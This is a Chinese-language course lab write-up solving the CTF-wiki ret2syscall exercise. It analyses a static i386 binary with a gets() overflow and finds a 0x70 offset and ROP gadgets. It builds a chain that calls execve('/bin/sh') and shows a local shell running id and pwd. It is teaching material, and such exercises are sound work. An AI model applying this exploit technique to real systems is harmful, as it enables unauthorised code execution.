# ret2syscall

> 讲义《实验 2 讲解 2026》第 31～38 页。样本是讲义配套的静态链接 i386 程序，本地文件名为 `rop`。

## 1. 样本与防护

| 项目 | 记录 |
| --- | --- |
| 文件 | [`rop`](rop)，735740 字节 |
| SHA-256 | `d0886c2165237b999c74266dae44eeb1e206c7f4deeb25687b20e95b830d86fe` |
| 类型 | ELF 32-bit LSB executable，Intel 80386，**静态链接**，带调试信息、未 strip |
| `main` | `0x08048e24` |
| 来源 | CTF-wiki basic-rop（讲义第 4 页列出的基础材料） |

`checksec`：

| 项目 | 结果 | 对本题的影响 |
| --- | --- | --- |
| Arch | i386-32-little | 32 位，系统调用参数走 `eax/ebx/ecx/edx` |
| RELRO | Partial RELRO | 与本题无关 |
| Stack | No canary found | 可以一路覆盖到返回地址 |
| NX | NX enabled | 不能执行栈上的 shellcode，只能复用已有指令 |
| PIE | No PIE (0x8048000) | 代码与 `.rodata` 地址固定，gadget 可以直接写常量 |
| Stripped / Debuginfo | No / Yes | 函数名和行号都在 |

静态链接是本题的关键：`int 0x80` 和 `pop` 系列 gadget 都在二进制里，不需要知道 libc 基址。

## 2. 程序在做什么

`main`（`0x08048e24`）的骨架与讲义一致：

```asm
8048e77: mov  DWORD PTR [esp],0x80be410   ; "This time, no system() and NO SHELLCODE!!!"
8048e7e: call _IO_puts
8048e83: mov  DWORD PTR [esp],0x80be43b   ; "What do you plan to do?"
8048e8a: call _IO_puts
8048e8f: lea  eax,[esp+0x1c]              ; buf
8048e93: mov  DWORD PTR [esp],eax
8048e96: call _IO_gets                    ; 无长度检查
8048e9b: mov  eax,0x0
8048ea0: leave
8048ea1: ret
```

`.rodata` 里另有一条现成的字符串：

```asm
0x080be408: "/bin/sh"
```

也就是说：没有 `system()`，也没有可执行数据段，但程序里有 `/bin/sh`、有 `int 0x80`、有给寄存器赋值的 gadget。思路就是用 ROP 链把 `execve` 的参数摆好，再执行 `int 0x80`。

## 3. 偏移

`main` 的序言和 ret2text 一样先做 16 字节对齐：

```asm
8048e24: push ebp
8048e25: mov  ebp,esp
8048e27: and  esp,0xfffffff0
8048e2a: add  esp,0xffffff80
```

`buf = esp+0x1c`，所以 `buf` 到返回地址是 `0x70`。用 `cyclic` 实测：

- 输入 200 字节模式串，gdb 在 `ret`（`0x08048ea1`）处读到 `[esp] = 0x62616164`；
- `pwn cyclic -l 0x62616164` 返回 **112 = 0x70**。

## 4. gadget 与系统调用参数

用 `ROPgadget` 在本机样本上核实（`objdump` 里 `int 0x80` 是 `cd 80` 的未对齐解码，因此按字节看）：

| 用途 | 地址 | 指令 |
| --- | --- | --- |
| 设置系统调用号 | `0x080bb196` | `pop eax ; ret` |
| 设置 ecx、ebx | `0x0806eb91` | `pop ecx ; pop ebx ; ret` |
| 设置 edx | `0x0806eb6a` | `pop edx ; ret` |
| 触发系统调用 | `0x08049421` | `int 0x80` |
| 参数 | `0x080be408` | `"/bin/sh"` |

`execve("/bin/sh", NULL, NULL)` 在 i386 上要求：

- `eax = 0xb`（11，`__NR_execve`）
- `ebx = 0x080be408`（路径）
- `ecx = 0`（argv）
- `edx = 0`（envp）

注意 `pop ecx ; pop ebx ; ret` 的弹栈顺序是 **先 ecx 再 ebx**，所以链上依次放 `0`、`0x080be408`，不能写反。

## 5. ROP 链

```
'A' * 0x70
+ pop_eax_ret      + 0xb
+ pop_ecx_ebx_ret  + 0 + 0x080be408
+ pop_edx_ret      + 0
+ int_80
```

`exploit.py` 里对应的常量就是上表。payload 共 144 字节，不含换行（`gets` 以换行结束）。

运行时验证：在 `main` 处下断点、再在 `int 0x80` 处下断点，命中时寄存器为

```
eax=0xb ebx=0x80be408 ecx=0 edx=0 eip=0x8049421
0x80be408: "/bin/sh"
```

一个小坑：`0x08049421` 这条 `int 0x80` 在程序启动阶段（`__libc_setup_tls`）也会被执行，如果一开始就在这个地址下断点，会先命中启动代码（`eax=0xf3` 等），看到的不是我们的链。正确做法是先 `b main`、`run`，再在 `0x08049421` 下断点、`continue`。

## 6. 实测结果

```
[+] Starting local process './rop': pid ...
[*] Switching to interactive mode
This time, no system() and NO SHELLCODE!!!
What do you plan to do?
$ echo PWNED; id; pwd
PWNED
uid=1000(jyl1st) gid=1000(jyl1st) groups=...
/mnt/e/课程/软件安全与网络/软件安全与网络第二次作业/software-security-ex2a/labs/classroom/ret2syscall
```

## 7. 结论与局限

- 本题不注入任何代码，完全复用程序里已有的 gadget 和字符串；NX 限制的是“执行栈上的数据”，挡不住“把已有指令串起来”。
- 静态链接让 `int 0x80` 与 `pop` gadget 的地址都落在二进制内，且 No PIE，所以整条链不依赖 libc 基址和栈地址，ASLR 开不开都能用。
- 偏移 `0x70` 与 ret2text 相同，是因为两者的 `main` 序言相同；换编译器或换样本仍要用 `cyclic` 实测，不能照抄。
- 只在本机 WSL 验证，未对远程环境复现。

## 8. 截图

截图位于 `screenshots/`：

| 文件 | 内容 |
| --- | --- |
| [`screenshots/ret2syscall_01_checksec.png`](screenshots/ret2syscall_01_checksec.png) | `file`、SHA-256 与 `checksec`：静态链接、NX enabled、No PIE |
| [`screenshots/ret2syscall_02_offset_cyclic.png`](screenshots/ret2syscall_02_offset_cyclic.png) | `cyclic` 崩溃值 `0x62616164`，`pwn cyclic -l` 得 112（`0x70`） |
| [`screenshots/ret2syscall_03_int80_regs.png`](screenshots/ret2syscall_03_int80_regs.png) | `int 0x80` 命中时 `eax=0xb ebx=0x80be408 ecx=0 edx=0`，`x/s $ebx` 显示 `/bin/sh` |
| [`screenshots/ret2syscall_04_shell.png`](screenshots/ret2syscall_04_shell.png) | 拿 shell 后 `id`、`whoami`、`pwd`、`ls -l rop` |
